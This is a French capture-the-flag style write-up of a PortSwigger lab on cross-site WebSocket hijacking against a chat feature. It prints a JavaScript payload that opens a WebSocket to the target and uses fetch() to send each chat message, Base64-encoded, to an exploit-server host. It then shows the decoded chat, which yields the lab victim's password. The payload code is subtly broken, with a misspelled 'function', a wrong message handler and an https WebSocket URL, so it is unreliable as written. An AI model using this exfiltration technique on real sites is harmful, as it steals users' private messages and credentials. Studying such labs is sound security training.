---
icon: plug
---

# Détournement de WebSocket inter-sites

### Cross-site WebSocket hijacking

{% embed url="https://portswigger.net/web-security/websockets/cross-site-websocket-hijacking/lab" %}

L’application est une boutique en ligne disposant d’une fonctionnalité de **chat en direct** implémentée à l’aide de **WebSockets**.\
À chaque visite de la page de chat, **l’intégralité de l’historique de la conversation est automatiquement chargée**, sans contrôle strict de l’origine de la requête.

<figure><img src="../../.gitbook/assets/{94E83C7A-8139-4ADB-9792-CB0929065B1A}.png" alt=""><figcaption></figcaption></figure>

Les messages échangés utilisent le format JSON suivant :

```json
{
    "user":"You",
    "content":"hi"
}
```

<figure><img src="../../.gitbook/assets/{94C75783-8DC8-4A12-8F33-DBDDBDF1AAC3}.png" alt=""><figcaption></figcaption></figure>

Exfiltrer l’historique du chat de la victime via une attaque de **détournement de WebSocket inter-sites**, puis utiliser les informations récupérées pour accéder à son compte.

***

#### Principe de l’attaque

L’**Exploit Server** est utilisé pour héberger un payload HTML/JavaScript qui :

1. Établit une connexion WebSocket vers le serveur de chat cible.
2. Envoie le message requis pour initialiser la communication (`READY`).
3. Intercepte tous les messages reçus via le WebSocket.
4. Exfiltre ces messages vers l’Exploit Server après encodage en Base64.

***

#### Payload utilisé

Un fichier `data.js` est créé avec le contenu suivant :

```javascript
<script>
var ws = new WebSocket("https://0aad0050046d2085eafd2fe700400041.web-security-academy.net/chat");
ws.onopen = functon() {
ws.send("READY");
};
ws.message = function(event) {
fetch("https://exploit-0ac70073043f200fea802ec601950065.exploit-server.net/?data=" + btoa(event.data));
};
</script>
```

Ce script s’exécute dans le navigateur de la victime lorsqu’elle visite l’Exploit Server et exploite automatiquement sa session authentifiée.

<figure><img src="../../.gitbook/assets/{34FBE443-4C58-4F8A-87E7-D301BD0EF96D}.png" alt=""><figcaption></figcaption></figure>

#### Données exfiltrées

Le serveur d’exploitation reçoit plusieurs chaînes encodées en Base64, par exemple :

{% code overflow="wrap" %}
```bash
eyJ1c2VyIjoiSGFsIFBsaW5lIiwiY29udGVudCI6IkhlbGxvLCBob3cgY2FuIEkgaGVscD8ifQ==
eyJ1c2VyIjoiWW91IiwiY29udGVudCI6IkkgZm9yZ290IG15IHBhc3N3b3JkIn0=
eyJ1c2VyIjoiSGFsIFBsaW5lIiwiY29udGVudCI6Ik5vIHByb2JsZW0gY2FybG9zLCBpdCZhcG9zO3MgYmlqajlrNjFtOGJqdjE4dWc2N3UifQ==
eyJ1c2VyIjoiWW91IiwiY29udGVudCI6IlRoYW5rcywgSSBob3BlIHRoaXMgZG9lc24mYXBvczt0IGNvbWUgYmFjayB0byBiaXRlIG1lISJ9
eyJ1c2VyIjoiQ09OTkVDVEVEIiwiY29udGVudCI6Ii0tIE5vdyBjaGF0dGluZyB3aXRoIEhhbCBQbGluZSAtLSJ9
```
{% endcode %}

Après décodage, l’historique complet du chat est reconstitué :

```json
{"user":"Hal Pline","content":"Hello, how can I help?"}
{"user":"You","content":"I forgot my password"}
{"user":"Hal Pline","content":"No problem carlos, it&apos;s bijj9k61m8bjv18ug67u"}
{"user":"You","content":"Thanks, I hope this doesn&apos;t come back to bite me!"}
{"user":"CONNECTED","content":"-- Now chatting with Hal Pline --"}
```

#### Résultat

Les informations sensibles récupérées permettent d’identifier les identifiants de la victime :

* **Utilisateur** : carlos
* **Mot de passe** : `bijj9k61m8bjv18ug67u`

Ces identifiants peuvent ensuite être utilisés pour se connecter au compte de Carlos et valider le laboratoire.
